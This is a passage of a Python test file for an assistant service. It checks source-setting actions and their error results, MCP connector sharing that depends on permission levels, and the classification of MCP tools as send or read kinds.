    assert {"source.list", "source.set", "source.seen"} <= set(svc.hub._extra_actions())
    await call("source.list")
    await call("source.set", id="mail", reach="off")
    await call("source.set", id="nope", reach="off")
    await call("source.set", id="mail", reach="maybe")
    await call("source.seen")
    assert [k for k, _ in sent] == ["result", "result", "fail", "fail", "result"]
    assert [b for k, b in sent if k == "fail"] == ["not_found", "failed"]
    assert view(svc)["mail"]["reach"] == "off"


def test_only_what_is_automatic_goes_to_another_device(svc: MuseService) -> None:
    connect(svc, *MIXED)
    server = svc.settings.mcp.servers[0]
    assert not svc.hub.connectors.shareable(server)  # the messages are on request
    level(svc, "mcp:home#messages", "automatic")
    assert svc.hub.connectors.shareable(server)
    level(svc, "mcp:home", "on_request")
    assert not svc.hub.connectors.shareable(server)


def test_kinds_are_what_the_marks_say() -> None:
    manager = MCPManager([])
    cfg = MCPServerSettings(name="home", url="https://h.example/mcp")
    assert manager._add_tools(cfg, Session(), SimpleNamespace(tools=list(MIXED)))
    tools = {t.original_name: t for t in manager.tools}
    assert tools["send_message"].kind == Kind.SEND and tools["send_message"].delivers
    assert tools["read_messages"].messages and not tools["read_messages"].delivers
    assert tools["look_up_note"].kind == Kind.READ
